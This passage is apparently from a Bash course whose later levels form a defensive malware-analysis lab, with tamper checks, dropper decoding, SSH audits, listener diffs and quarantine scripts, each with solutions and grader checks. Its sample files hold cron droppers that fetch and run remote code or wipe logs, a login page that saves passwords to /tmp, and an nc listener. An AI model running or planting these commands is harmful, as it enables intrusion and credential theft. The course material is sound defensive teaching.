  echo "usage: main.sh [-v] [-l LEVEL] [-o FILE] HOST..."
  exit 2
}

level=info output=none verbose=no
while getopts ":vl:o:" option; do
  case $option in
    v) verbose=yes ;;
    l) level=$OPTARG ;;
    o) output=$OPTARG ;;
    *) usage ;;
  esac
done
shift $((OPTIND - 1))
(($#)) || usage

echo "level=$level output=$output verbose=$verbose"
for host in "$@"; do
  echo "host $host"
done
```

## hints

- In `":vl:o:"`, a colon **after** a letter means that it takes a value.
- The colon at the very front tells `getopts` to stay quiet, so you can print your own message.
- For an unknown option or a missing value, `$option` becomes `?` or `:`. A `*)` branch catches both.
- `shift $((OPTIND - 1))` removes the options and leaves the hosts.

## debrief

`getopts` follows the usual rules: options come first, short flags can be joined, and parsing stops at the first plain word. In the fourth hidden case, `-l` comes after a host, so it counts as a host itself.

## check

- case main: A level and two hosts
- case joined: Joined flags and a file
- case unknown: An option that does not exist
- case novalue: An option after a host
- case missing: An option with no value
- exit unknown 2
- exit missing 2
- require /getopts/: Use getopts to read the options.

@@@ level sh-30
title: Down the tree
act: 4
concepts: recursion, local, depth
read: bash-recursion, linux-processes

## brief

`ps.txt` lists processes as `PID PPID NAME`, where `PPID` is the parent. Write a recursive function that prints the tree below process 1, two spaces deeper at each level:

```text
1 init
  210 sshd
    388 bash
```

Children print in the order they appear in the file. After the tree, print `depth: N`, where process 1 alone is depth 1.

## files

```file ps.txt
1 0 init
210 1 sshd
300 1 nginx
388 210 bash
301 300 nginx
412 388 vim
302 300 nginx
```

```file ps.txt case=chain
5 4 e
4 3 d
3 2 c
2 1 b
1 0 a
```

```file ps.txt case=alone
1 0 init
9 8 stray
```

## starter

```bash starter
#!/bin/bash
show() {
  pid=$1
  while read -r child parent name; do
    if [[ $parent == "$pid" ]]; then
      echo "$child $name"
    fi
  done < ps.txt
}
show 0
```

## solution

```bash solution
#!/bin/bash
deepest=0
show() {
  local wanted=$1 level=$2 child parent name
  while read -r child parent name; do
    [[ $parent == "$wanted" ]] || continue
    printf '%*s%s %s\n' $(((level - 1) * 2)) '' "$child" "$name"
    ((level > deepest)) && deepest=$level
    show "$child" $((level + 1))
  done < ps.txt
}
show 0 1
echo "depth: $deepest"
```

## hints

- After printing a child, call the same function for that child.
- Without `local`, the inner call overwrites the outer call's variables. This is the usual bug.
- Pass the level as a second argument, and add 1 on each call.
- `printf '%*s' 4 ''` prints four spaces.

## debrief

The shape is the same as in any language: handle one item, then call yourself on what is below it. Process trees matter in investigations. A web server that starts a shell is a warning sign, and only the tree shows it.

## check

- case main: Three branches
- case chain: A straight line, listed backwards
- case alone: One process and a stray

@@@ level sh-31
title: Last in, first out
act: 4
concepts: local -n, array append, unset
read: bash-arrays, bash-functions

## brief

Bash has no classes, but functions can share a structure if you pass the **name** of an array. Write a stack:

- `push NAME ITEM`: add an item to the array called `NAME`
- `pop NAME`: remove the newest item and store it in the variable `REPLY`. Return 1 if the stack is empty.
- `size NAME`: print how many items there are

Several stacks must work side by side, and items can contain spaces.

## starter

```bash starter
#!/bin/bash
push() {
  local -n stack=$1
  :
}

pop() {
  return 1
}

size() {
  echo 0
}
```

## solution

```bash solution
#!/bin/bash
push() {
  local -n stack=$1
  stack+=("$2")
}

pop() {
  local -n stack=$1
  ((${#stack[@]})) || return 1
  REPLY=${stack[-1]}
  unset 'stack[-1]'
}

size() {
  local -n stack=$1
  echo "${#stack[@]}"
}
```

```bash tail
undo=() todo=()
push undo "edit hosts"
push undo "add rule"
push todo "call ana"
size undo
size todo
pop undo && echo "popped: $REPLY"
push undo "close port"
pop undo && echo "popped: $REPLY"
pop undo && echo "popped: $REPLY"
pop undo || echo "undo is empty"
size undo
echo "left: ${todo[*]}"
```

## hints

- `local -n stack=$1` makes `stack` another name for the caller's array.
- `stack+=("$2")` adds one item. Without the brackets, it glues text to item 0.
- `${stack[-1]}` is the last item, and `unset 'stack[-1]'` removes it.
- Quote the `unset`, so Bash does not treat the brackets as a file pattern.

## debrief

Name references let a function change the caller's data without global variables. Printing the popped value instead would mean calling `$(pop undo)`, which runs in a subshell where the removal is lost.

## check

- case main: Two stacks side by side

@@@ level sh-32
title: Test your script
act: 4
concepts: testing, comparing output, printf
read: bash-testing, bash-functions

## brief

Write a tiny test helper, `expect NAME WANT COMMAND ARGS...`. It runs the command and compares what it prints with `WANT`:

- the same: print `pass NAME`
- different: print `FAIL NAME: wanted [WANT] got [ACTUAL]`

Keep totals in `passed` and `failed`. Then write `finish`, which prints `N passed, M failed` and returns 1 if anything failed.

A test must never stop the ones after it, even if the command fails.

## starter

```bash starter
#!/bin/bash
passed=0 failed=0

expect() {
  local name=$1 want=$2
  shift 2
  "$@"
}

finish() {
  echo "$passed passed, $failed failed"
}
```

## solution

```bash solution
#!/bin/bash
passed=0 failed=0

expect() {
  local name=$1 want=$2 got
  shift 2
  got=$("$@")
  if [[ $got == "$want" ]]; then
    passed=$((passed + 1))
    echo "pass $name"
  else
    failed=$((failed + 1))
    echo "FAIL $name: wanted [$want] got [$got]"
  fi
}

finish() {
  echo "$passed passed, $failed failed"
  ((failed == 0))
}
```

```bash tail
upper() { echo "${1^^}"; }
port_of() { echo "${1##*:}"; }
give_up() { echo "stopping"; exit 9; }

expect "upper case" "ABC" upper abc
expect "port" "443" port_of web01:443
expect "with spaces" "A B" upper "a b"
expect "is literal" "*" upper abc
expect "survives exit" "stopping" give_up
finish || echo "finish returned 1"
passed=0 failed=0
expect "alone" "X" upper x
finish && echo "all good"
```

## hints

- After `shift 2`, `"$@"` is the command with its arguments. `got=$("$@")` runs it and keeps the output.
- `$( )` runs in a subshell, so an `exit` inside it does not end your script.
- Quote `"$want"` inside `[[ ]]`, or `*` will match everything.
- Update the totals in `expect` itself, not in a subshell, or the change is lost.

## debrief

Forty lines like these are enough to test a real script. For more, look at `bats`, which adds set-up steps and reports. `shellcheck` finds many bugs before you run anything at all.

## check

- case main: Passing, failing and exiting commands

@@@ level sh-13
title: Tamper check
act: 5
concepts: sha256sum, while read, file tests
read: bash-hashing

## brief

The deployment left a manifest of known-good hashes, `manifest.sha256`, in the format `sha256sum` writes (`hash  path`). Check every entry:

- if the file is missing: `MISSING path`
- if its hash differs: `MODIFIED path`

Finish with `N problem(s)`; if everything matches, print `All files intact` instead.

## files

```file manifest.sha256
f29dac8c410bba3fee0e5675e7ee6708b99ede37bc2d8451285ab3534ab1b82b  site/index.html
4b1e0e5bd0a5a7cfbd7a1ba3e1c6b3c3a2b6f1d8e8a0c9e2d4f5a6b7c8d9e0f1  site/login.php
fa2dea94624f41b73b6bd0aba529717795dfb007842c0fba6a590a86e128d4dd  site/robots.txt
```

```file site/index.html
<h1>Kestrel Freight</h1>
```

```file site/login.php
<?php include "auth.php"; file_put_contents("/tmp/.c", $_POST["pass"]); ?>
```

```file manifest.sha256 case=intact
f29dac8c410bba3fee0e5675e7ee6708b99ede37bc2d8451285ab3534ab1b82b  site/index.html
7ce3801ceb050388b5a5c64c37f40450befebcb598fd0520b8f78a062d8189e4  site/login.php
fa2dea94624f41b73b6bd0aba529717795dfb007842c0fba6a590a86e128d4dd  site/robots.txt
```

```file site/login.php case=intact
<?php include "auth.php"; ?>
```

```file site/robots.txt case=intact
User-agent: *
Disallow: /admin/
```

## starter

```bash starter
#!/bin/bash
problems=0
while read -r expected path; do
  # Check the file exists, then compare its hash.
  :
done < manifest.sha256
echo "$problems problem(s)"
```

## solution

```bash solution
#!/bin/bash
problems=0
while read -r expected path; do
  if [ ! -f "$path" ]; then
    echo "MISSING $path"
    problems=$((problems + 1))
    continue
  fi
  actual=$(sha256sum "$path" | awk '{print $1}')
  if [ "$actual" != "$expected" ]; then
    echo "MODIFIED $path"
    problems=$((problems + 1))
  fi
done < manifest.sha256
if [ "$problems" -eq 0 ]; then
  echo "All files intact"
else
  echo "$problems problem(s)"
fi
```

## hints

- `while read -r expected path; do ... done < manifest.sha256` reads the two columns of each line.
- `[ ! -f "$path" ]` is true when the file does not exist.
- `sha256sum "$path" | awk '{print $1}'` gives just the hash.
- `sha256sum -c manifest.sha256` does the whole check in one go; here you are rebuilding it so you can control the output.

## debrief

File integrity monitoring (AIDE, Tripwire, osquery's FIM) works exactly like this, and only as well as the manifest is protected: an attacker who can rewrite `manifest.sha256` can hide anything. Real deployments sign the manifest or keep it off the host.

## check

- case main: The deployed site
- case intact: Nothing changed

@@@ level sh-14
title: Decode the dropper
act: 5
concepts: grep -o, base64 -d, loops
read: bash-encoding

## brief

The cron review turned up lines that run `echo <base64> | base64 -d | sh`. Pull each encoded blob out of `suspicious.txt`, decode it, and print what it would have run:

```text
[1] curl -s http://203.0.113.77/k | sh
```

Number the payloads from 1 in file order. A blob is the word straight after `echo` when the line pipes it into `base64 -d` or `base64 --decode`.

## files

```file suspicious.txt
*/10 * * * * echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjc3L2sgfCBzaAo= | base64 -d | sh
*/5 * * * * echo hello from cron >> /var/log/cron-test.log
@reboot echo d2dldCAtcU8tIGh0dHA6Ly8xOTguNTEuMTAwLjIwL20gfCBiYXNoCg== | base64 --decode | bash
```

```file suspicious.txt case=one
0 * * * * echo cm0gLXJmIC92YXIvbG9nLyoK | base64 -d | sh
```

## starter

```bash starter
#!/bin/bash
n=0
grep -oE 'echo [A-Za-z0-9+/=]+ \| base64 (-d|--decode)' suspicious.txt | while read -r _ blob _; do
  n=$((n + 1))
  # Decode $blob and print it with its number.
done
```

## solution

```bash solution
#!/bin/bash
n=0
grep -oE 'echo [A-Za-z0-9+/=]+ \| base64 (-d|--decode)' suspicious.txt | while read -r _ blob _; do
  n=$((n + 1))
  echo "[$n] $(echo "$blob" | base64 -d)"
done
```

## hints

- `grep -oE` prints only the matching part of each line, one match per line.
- `read -r _ blob _` keeps the second word (the blob) and throws the rest away.
- `echo "$blob" | base64 -d` decodes it; wrap that in `$( )` to print it on the same line as the number.

## debrief

Decoding inside a sandbox is fine; piping the result into `sh` to "see what it does" is not. Always decode to text and read it. The hidden payload here wipes logs: attackers often clean up after themselves.

## check

- case main: Two encoded payloads
- case one: A destructive payload

@@@ level sh-15
title: SSH audit
act: 5
concepts: config parsing, case-insensitive matching, defaults
read: bash-loops, linux-ssh

## brief

Audit `image/etc/ssh/sshd_config` against this policy, printing `PASS` or `FAIL` for each setting in this order:

| Setting | Required | Default if absent |
| --- | --- | --- |
| PermitRootLogin | `no` | `prohibit-password` |
| PasswordAuthentication | `no` | `yes` |
| PermitEmptyPasswords | `no` | `no` |
| X11Forwarding | `no` | `no` |
| MaxAuthTries | `4` or fewer | `6` |

```text
FAIL PermitRootLogin=yes
PASS PasswordAuthentication=no
```

Two sshd quirks matter: keywords are **case-insensitive**, and when a keyword appears twice, **the first value wins**. Ignore comments and blank lines.

## files

```file image/etc/ssh/sshd_config
# Kestrel hardened baseline (2023)
Port 22
PermitRootLogin yes
#PasswordAuthentication yes
passwordauthentication no
X11Forwarding yes
MaxAuthTries 3
PasswordAuthentication yes
Subsystem sftp /usr/lib/openssh/sftp-server
```

```file image/etc/ssh/sshd_config case=empty
# everything left at the defaults
Port 2222
```

## starter

```bash starter
#!/bin/bash
CONFIG=image/etc/ssh/sshd_config

# value KEYWORD DEFAULT: print the first value set for KEYWORD, or DEFAULT
value() {
  echo "$2"
}

v=$(value PermitRootLogin prohibit-password)
if [ "$v" = "no" ]; then echo "PASS PermitRootLogin=$v"; else echo "FAIL PermitRootLogin=$v"; fi
```

## solution

```bash solution
#!/bin/bash
CONFIG=image/etc/ssh/sshd_config

value() {
  local found
  found=$(grep -iE "^[[:space:]]*$1[[:space:]]+" "$CONFIG" | head -1 | awk '{print $2}')
  echo "${found:-$2}"
}

check_no() {
  local v
  v=$(value "$1" "$2")
  if [ "$v" = "no" ]; then echo "PASS $1=$v"; else echo "FAIL $1=$v"; fi
}

check_no PermitRootLogin prohibit-password
check_no PasswordAuthentication yes
check_no PermitEmptyPasswords no
check_no X11Forwarding no

tries=$(value MaxAuthTries 6)
if [ "$tries" -le 4 ]; then echo "PASS MaxAuthTries=$tries"; else echo "FAIL MaxAuthTries=$tries"; fi
```

## hints

- `grep -iE "^[[:space:]]*PermitRootLogin[[:space:]]+"` finds the keyword at the start of a line in any case, and skips `#PermitRootLogin` comments.
- `head -1` keeps the first match, because sshd uses the first value it reads.
- `${found:-$2}` uses the default when nothing was found.
- A small helper function for the four "must be no" settings keeps the script short.

## debrief

The "first value wins" rule catches people out: appending `PasswordAuthentication no` to the end of a file that already says `yes` changes nothing. `sshd -T` prints the effective configuration and is the authoritative check on a live host.

## check

- case main: A drifted config
- case empty: All defaults

@@@ level sh-19
title: New listeners
act: 5
concepts: sed -E capture groups, sort -u, comm
read: bash-sed, bash-pipes

## brief

A backdoor often means a new listening port. `listeners.txt` is the output of `ss -tlnp` on the server now; `baseline.txt` lists the `port process` pairs that should be listening, one per line.

Extract a `port process` pair from each listener (the port is the number after the last `:` in the local address, the process is the first name inside `users:(("...`), drop duplicates, and compare with the baseline:

```text
NEW 4444 nc
GONE 631 cupsd
```

Print all `NEW` lines, then all `GONE` lines, each in `sort` order. If nothing changed, print `No changes`.

## files

```file listeners.txt
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=812,fd=3))
LISTEN 0      5            0.0.0.0:4444      0.0.0.0:*     users:(("nc",pid=3310,fd=3))
LISTEN 0      511          0.0.0.0:80        0.0.0.0:*     users:(("nginx",pid=901,fd=6),("nginx",pid=902,fd=6))
LISTEN 0      128             [::]:22           [::]:*     users:(("sshd",pid=812,fd=4))
```

```file baseline.txt
22 sshd
80 nginx
631 cupsd
```

```file listeners.txt case=same
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=812,fd=3))
LISTEN 0      511          0.0.0.0:80        0.0.0.0:*     users:(("nginx",pid=901,fd=6))
LISTEN 0      5          127.0.0.1:631       0.0.0.0:*     users:(("cupsd",pid=640,fd=7))
```

## starter

```bash starter
#!/bin/bash
# Turn each listener line into "port process".
tail -n +2 listeners.txt
```

## solution

```bash solution
#!/bin/bash
current=$(tail -n +2 listeners.txt | sed -E 's/^[A-Z]+ +[0-9]+ +[0-9]+ +[^ ]*:([0-9]+) .*users:\(\("([^"]+)".*/\1 \2/' | sort -u)
expected=$(sort -u baseline.txt)
new=$(comm -13 <(echo "$expected") <(echo "$current"))
gone=$(comm -23 <(echo "$expected") <(echo "$current"))
if [ -z "$new" ] && [ -z "$gone" ]; then
  echo "No changes"
  exit 0
fi
[ -n "$new" ] && echo "$new" | sed 's/^/NEW /'
[ -n "$gone" ] && echo "$gone" | sed 's/^/GONE /'
exit 0
```

## hints

- `tail -n +2` skips the header line.
- A capture group in `sed -E` is reused as `\1`: `s/.*:([0-9]+) .*users:\(\("([^"]+)".*/\1 \2/` keeps the port and the first process name. Escape the literal brackets.
- `sort -u` sorts and drops duplicates (sshd listens on IPv4 and IPv6).
- `comm -13 a b` prints lines only in `b`; `comm -23 a b` prints lines only in `a`. Both files must be sorted the same way.

## debrief

Port 4444 with `nc` behind it is about as loud as a backdoor gets, but the method is the point: snapshot, compare with a baseline, investigate the difference. Configuration drift and new listeners are what host monitoring tools alert on.

## check

- case main: A new listener
- case same: Nothing changed

@@@ level sh-33
title: What is it really?
act: 6
concepts: magic bytes, case, cut
read: malware-safety, malware-static

## brief

Welcome to the malware lab. Every sample here is **made up and harmless**. The methods are the real ones.

A file's name can lie, but its first bytes rarely do. Each line of `samples.txt` is `<name> <first bytes in hex>`. Work out the real type:

| Starts with | Type |
| --- | --- |
| `4d5a` | `exe` |
| `7f454c46` | `elf` |
| `504b0304` | `zip` |
| `25504446` | `pdf` |
| `2321` | `script` |
| anything else | `unknown` |

Print `<name>: <type>`, adding ` MISMATCH` when the name ends in `.pdf`, `.jpg` or `.txt` and the type is `exe`, `elf` or `script`.

## files

```file samples.txt
invoice.pdf 4d5a9000030000000400
manual.pdf 255044462d312e370a25
update 7f454c46020101000000
photo.jpg ffd8ffe000104a464946
```

```file samples.txt case=more
notes.txt 23212f62696e2f7368
notes.zip 504b03041400
run.sh 23212f62696e2f7368
odd.jpg 7F454C4602
short.txt 4d
a4d5a.bin 004d5a
```

## starter

```bash starter
#!/bin/bash
while read -r name bytes; do
  case $bytes in
    4d5a*) type=exe ;;
  esac
  echo "$name: $type"
done < samples.txt
```

## solution

```bash solution
#!/bin/bash
while read -r name bytes; do
  case ${bytes,,} in
    4d5a*) type=exe ;;
    7f454c46*) type=elf ;;
    504b0304*) type=zip ;;
    25504446*) type=pdf ;;
    2321*) type=script ;;
    *) type=unknown ;;
  esac
  note=
  case $name.$type in
    *.pdf.exe | *.jpg.exe | *.txt.exe | *.pdf.elf | *.jpg.elf | *.txt.elf | *.pdf.script | *.jpg.script | *.txt.script)
      note=" MISMATCH" ;;
  esac
  echo "$name: $type$note"
done < samples.txt
```

## hints

- Set the type on **every** pass. Otherwise a file inherits the type of the line before it.
- `${bytes,,}` makes the hex lower case.
- Two tests joined with `&&` find a mismatch: `[[ $name =~ \.(pdf|jpg|txt)$ && $type =~ ^(exe|elf|script)$ ]]`.
- The pattern `4d5a*` only matches at the start.

## debrief

These are called magic bytes, and the `file` command knows thousands of them. On a real file, `xxd -l 8 sample` shows the first eight. A picture that starts like a program is worth a very close look.

## check

- case main: One impostor
- case more: Capitals, short files and honest scripts

@@@ level sh-34
title: Hidden in hex
act: 6
concepts: xxd -r -p, strings, grep
read: malware-static, bash-encoding

## brief

`dump.txt` is a hex dump of a sample: an offset, a colon, hex bytes in pairs, then a comment after `;`. Rebuild the bytes and print the readable strings of **8 or more** characters.

After the strings, print `url: ` for each string that contains `http`, with `http` turned into `hxxp` and every `.` into `[.]`:

```text
loader started
http://cdn.example/a
url: hxxp://cdn[.]example/a
```

## files

```file dump.txt
0000: 01 02 00 6c 6f 61 64 65 72 20 73 74 ; row 0
000c: 61 72 74 65 64 00 9a ff 00 73 68 6f ; row 1
0018: 72 74 00 68 74 74 70 3a 2f 2f 63 64 ; row 2
0024: 6e 2e 65 78 61 6d 70 6c 65 2f 61 00 ; row 3
0030: 81 00 07 77 61 69 74 69 6e 67 20 66 ; row 4
003c: 6f 72 20 74 69 6d 65 72 00 ; row 5
```

```file dump.txt case=quiet
0000: ff d8 00 6e 6f 74 68 69 6e 67 20 74 ; row 0
000c: 6f 20 73 65 65 20 68 65 72 65 00 90 ; row 1
0018: 90 74 69 6e 79 00 ; row 2
```

## starter

```bash starter
#!/bin/bash
cut -d: -f2 dump.txt
```

## solution

```bash solution
#!/bin/bash
found=$(cut -d: -f2 dump.txt | cut -d';' -f1 | xxd -r -p | strings -n 8)
echo "$found"
echo "$found" | grep http | sed 's/http/hxxp/g; s/\./[.]/g; s/^/url: /'
exit 0
```

## hints

- Take the middle column: cut at `:` for the second part, then at `;` for the first.
- `xxd -r -p` turns plain hex back into bytes, and ignores spaces.
- `strings -n 8` prints readable runs of at least eight characters.
- In `sed`, a dot has to be escaped: `s/\./[.]/g`.

## debrief

One pipeline takes you from a hex dump to an address you can block. Nothing in the sample ran. The bytes were only read, turned into text and searched.

## check

- case main: A sample with an address
- case quiet: A sample without one

@@@ level sh-35
title: Layer cake
act: 6
concepts: while, base64 -d, counting
read: malware-static, bash-encoding

## brief

Some samples wrap their settings in Base64 again and again, hoping that you give up. `blob.txt` holds text that was encoded an unknown number of times. The original contains `server=`.

Keep decoding until you see `server=`, then print the number of layers and each setting on its own line, with dots defanged as `[.]`:

```text
layers: 4
server=relay[.]example
port=8443
```

If 10 layers are not enough, or the text stops being valid Base64, print `gave up` and exit with status 1.

## files

```file blob.txt
V1hwS1YyVlhVblJXYm14UlYwVndjMWxyWkVkT1ZYaDBWbXBTV2xaNlJqTlphMlJXV2pKT1NFOVliR3RTUkVFd1ZHdFNVbVZyVG01UVZEQTk=
```

```file blob.txt case=one
c2VydmVyPTIwMy4wLjExMy44MCBwb3J0PTUzCg==
```

```file blob.txt case=junk
this is not base64 at all!
```

## starter

```bash starter
#!/bin/bash
text=$(cat blob.txt)
echo "$text" | base64 -d
```

## solution

```bash solution
#!/bin/bash
text=$(cat blob.txt)
layers=0
while [[ $text != *server=* ]]; do
  if ((layers == 10)) || ! text=$(echo "$text" | base64 -d 2>/dev/null); then
    echo "gave up"
    exit 1
  fi
  layers=$((layers + 1))
done
echo "layers: $layers"
for setting in $text; do
  echo "${setting//./[.]}"
done
```

## hints

- `while [[ $text != *server=* ]]; do` repeats until the word appears.
- `text=$(echo "$text" | base64 -d)` peels off one layer.
- `base64 -d` fails on bad input, so you can test it: `if ! text=$(...); then`.
- Always limit a loop like this. A counter stops it running for ever.
- `${setting//./[.]}` replaces every dot.

## debrief

Base64 hides text from a quick glance and nothing more. The limit on the loop matters: samples are sometimes built to keep an automatic tool busy for ever.

## check

- case main: Several layers
- case one: A single layer
- case junk: Not Base64 at all
- exit junk 1

@@@ level sh-36
title: Read the trick
act: 6
concepts: ${v:pos:len}, eval-free parsing
read: malware-safety, bash-strings

## brief

`sample.txt` is a harmless imitation of a script that hides words by picking letters out of a string. **Do not run it**: read it.

It has one line `k=<letters>`, then lines such as `w1=${k:3:1}${k:0:2}`. Each `${k:POS:LEN}` means `LEN` characters of `k`, starting at `POS`. A line may also contain plain text.

Work out each word and print it as `w1 = <text>`. Ignore any other line.

## files

```file sample.txt
# imitation script, for analysis practice only
k=axmple.updtn/o
w1=${k:7:1}${k:8:2}${k:0:1}te
w2=${k:6:1}e${k:1:1}${k:0:1}${k:2:4}
w3=${k:12:1}${k:11:1}${k:13:1}${k:10:1}e.txt
run $w1$w2$w3
```

```file sample.txt case=second
k=0123456789abc
echo hello
part=${k:10:3}-${k:0:10}
none=plain
```

## starter

```bash starter
#!/bin/bash
k=
while IFS= read -r line; do
  if [[ $line == k=* ]]; then
    k=${line#k=}
  fi
done < sample.txt
echo "$k"
```

## solution

```bash solution
#!/bin/bash
k=
piece='\$\{k:([0-9]+):([0-9]+)\}'
while IFS= read -r line; do
  if [[ $line == k=* ]]; then
    k=${line#k=}
  elif [[ $line =~ ^([a-z0-9]+)=(.*)$ ]]; then
    name=${BASH_REMATCH[1]}
    text=${BASH_REMATCH[2]}
    while [[ $text =~ $piece ]]; do
      found=${BASH_REMATCH[0]}
      letters=${k:BASH_REMATCH[1]:BASH_REMATCH[2]}
      text=${text/"$found"/$letters}
    done
    echo "$name = $text"
  fi
done < sample.txt
```

## hints

- `[[ $line =~ ^([a-z0-9]+)=(.*)$ ]]` splits a line. The parts land in `BASH_REMATCH[1]` and `BASH_REMATCH[2]`.
- Keep a pattern with special characters in a variable, and leave it unquoted after `=~`.
- While the text still holds a `${k:POS:LEN}`, swap the first one for its letters.
- `${k:3:1}` takes one character from position 3. The numbers can be variables.

## debrief

Slicing letters out of a string is one of the most common ways to hide a command in shell malware. The quick way to read it is to run it with `eval`, which is just what its author hopes for. Ten more minutes of parsing keeps you safe.

## check

- case main: Three hidden words
- case second: Plain text mixed in
- forbid /\b(eval|source)\b/: Do not run the sample. Read it as text.

@@@ level sh-37
title: Indicator sheet
act: 6
concepts: grep -oE, sort -u, sed
read: malware-iocs, bash-grep, bash-sed

## brief

Turn an analyst's notes into an indicator sheet. From `notes.txt`, collect:

- `ip`: IPv4 addresses, leaving out any that start with `10.` or `192.168.`
- `domain`: names ending in `.example`, in lower case
- `md5`: 32-digit hex hashes, in lower case (a longer hash is not an MD5)

Print each one once, sorted within its group, in that order of groups. Defang addresses and names by turning every `.` into `[.]`. End with `N indicators`.

```text
ip 198[.]51[.]100[.]7
domain cdn[.]example
2 indicators
```

## files

```file notes.txt
Sample 0873027b844ae38016b15b5e094e4e73 calls CDN.example and 198.51.100.7.
Lab machine 192.168.4.9 also resolved cdn.example and mail.relay.example.
Second run: 0873027B844AE38016B15B5E094E4E73, 203.0.113.12, 198.51.100.7
SHA-256 for the archive: 562470ccf5f1076038861e1e00291fbe227191037df55c9cd430ad22e30945fe
```

```file notes.txt case=quiet
Nothing left the lab. Only 10.0.0.5 and 10.9.8.7 were seen.
```

## starter

```bash starter
#!/bin/bash
grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' notes.txt
```

## solution

```bash solution
#!/bin/bash
sheet=$(
  grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' notes.txt | grep -vE '^(10|192\.168)\.' | sort -u | sed 's/\./[.]/g; s/^/ip /'
  grep -oiE '([a-z0-9-]+\.)+example' notes.txt | tr 'A-Z' 'a-z' | sort -u | sed 's/\./[.]/g; s/^/domain /'
  grep -oiwE '[0-9a-f]{32}' notes.txt | tr 'A-Z' 'a-z' | sort -u | sed 's/^/md5 /'
)
if [[ -n $sheet ]]; then
  echo "$sheet"
  echo "$(echo "$sheet" | wc -l) indicators"
else
  echo "0 indicators"
fi
```

## hints

- `grep -oE` prints only the part that matched.
- `grep -v` drops lines. Use it on the addresses to leave out the internal ranges.
- `grep -w` only accepts whole words, so 32 digits inside a longer hash do not count.
- `tr 'A-Z' 'a-z'` before `sort -u` merges names that differ only by case.
- `sed 's/^/ip /'` puts a label at the front of each line.

## debrief

Sheets like this feed firewalls and search tools, so duplicates and internal addresses do real harm. Blocking your own gateway because it was in the notes is a mistake people make once.

## check

- case main: Repeats, capitals and a longer hash
- case quiet: Nothing to report

@@@ level sh-38
title: Quarantine
act: 6
difficulty: boss
concepts: everything from the lab
read: malware-static, malware-iocs, bash-functions

## brief

A folder of unknown files needs sorting. The samples are harmless text. `known.txt` lists hashes as `<sha256> <family>`.

For each file in `inbox/`, in name order, work out a score:

- 50 if its SHA-256 is in `known.txt`
- 30 if it holds a run of 40 or more Base64 characters (`A-Z a-z 0-9 + /`)
- 20 if it mentions a name ending in `.example`
- 20 if its name has a double ending: `.pdf`, `.docx` or `.jpg`, then another ending

Print a line for each file, with the family in brackets when it is known:

```text
invoice.pdf.txt 120 quarantine (cratefly)
meeting notes.txt 0 keep
```

The action is `quarantine` from 50, `review` from 20, otherwise `keep`. **Move** quarantined files into `vault/`, which may not exist yet, adding `.locked` to the name. End with `N quarantined, M to review`.

Leave `known.txt` and the other files alone. File names can contain spaces.

## files

```file known.txt
b2583b4b36d7fef66bc1e4a44c058f92c2ce8b92cccffebb644fc0039ee88ac1 cratefly
50a13a43553708758c7f0ac54dcc9f901a01c97029c89e02e47d5c790522fccb dustmoth
```

```file inbox/invoice.pdf.txt
Invoice 1042
blob=dGhpcyB0ZXh0IGlzIG9ubHkgaGVyZSB0byBiZSBsb25nIGVub3VnaA==
ask billing.example
```

```file "inbox/meeting notes.txt"
Room 4 at ten. Bring the rota.
```

```file inbox/run.txt
settings=dGhpcyB0ZXh0IGlzIG9ubHkgaGVyZSB0byBiZSBsb25nIGVub3VnaA==
```

```file inbox/links.txt
See wiki.example for the guide.
```

```file inbox/holiday.jpg.txt case=second
dGhpcyB0ZXh0IGlzIG9ubHkgaGVyZSB0byBiZSBsb25nIGVub3VnaA==
```

```file inbox/all.txt case=second
plain
```

## starter

```bash starter
#!/bin/bash
for path in inbox/*; do
  name=${path##*/}
  hash=$(sha256sum "$path" | cut -d' ' -f1)
  echo "$name $hash"
done
```

## solution

```bash solution
#!/bin/bash
declare -A family
while read -r hash name; do
  family[$hash]=$name
done < known.txt

quarantined=0 review=0
mkdir -p vault
for path in inbox/*; do
  name=${path##*/}
  hash=$(sha256sum "$path" | cut -d' ' -f1)
  known=${family[$hash]:-}
  score=0
  [[ -n $known ]] && score=$((score + 50))
  grep -qE '[A-Za-z0-9+/]{40}' "$path" && score=$((score + 30))
  grep -qE '[A-Za-z0-9-]+\.example' "$path" && score=$((score + 20))
  [[ $name =~ \.(pdf|docx|jpg)\.[^.]+$ ]] && score=$((score + 20))

  action=keep
  if ((score >= 50)); then
    action=quarantine
    quarantined=$((quarantined + 1))
    mv "$path" "vault/$name.locked"
  elif ((score >= 20)); then
    action=review
    review=$((review + 1))
  fi
  echo "$name $score $action${known:+ ($known)}"
done
echo "$quarantined quarantined, $review to review"
```

```bash tail
echo "--- after"
find inbox vault -type f | sort
```

## hints

- Load `known.txt` into an associative array first: hash to family.
- `grep -q` prints nothing and only sets the exit status, which suits `&&`.
- `[[ $name =~ \.(pdf|docx|jpg)\.[^.]+$ ]]` finds a double ending.
- `mkdir -p vault` succeeds even if the folder exists.
- `${known:+ ($known)}` adds the brackets only when there is a family.
- Quote every path. One of the names has a space in it.

## debrief

Real mail gateways work on the same lines: known hashes first, then clues that add up. Moving a file and renaming it so that nothing opens it by accident is what quarantine means. Nobody deletes evidence.

## check

- case main: Four files, one known
- case second: Two more files

@@@ level sh-16
title: Quote everything
act: 7
concepts: word splitting, globs, "$f", --
read: bash-quoting, vuln-shell-quoting

## brief

The nightly job copies every report into `backup/`. It was written with `for f in $(ls reports)` and unquoted variables, so the file `q1 summary.txt` becomes two words, and a name with `*` in it expands to other files.

Rewrite it so every file is copied under its exact name and reported as `copied <name>`. Loop over the glob `reports/*` and quote every variable. The checker lists `backup/` afterwards.

## files

```file "reports/q1 summary.txt"
Q1 numbers
```

```file reports/q2.txt
Q2 numbers
```

```file "reports/[draft] q3.txt" case=nasty
draft
```

```file reports/*.txt case=nasty
literal star
```

```file reports/-v case=nasty
dash
```

## starter

```bash starter
#!/bin/bash
mkdir -p backup
for f in $(ls reports); do
  cp reports/$f backup/
  echo "copied $f"
done
```

## solution

```bash solution
#!/bin/bash
mkdir -p backup
for f in reports/*; do
  [ -e "$f" ] || continue
  name=${f#reports/}
  cp -- "$f" "backup/$name"
  echo "copied $name"
done
```

```bash tail
echo "--- backup/"
ls backup
```

## hints

- `for f in reports/*` hands you each path as one word, spaces and all.
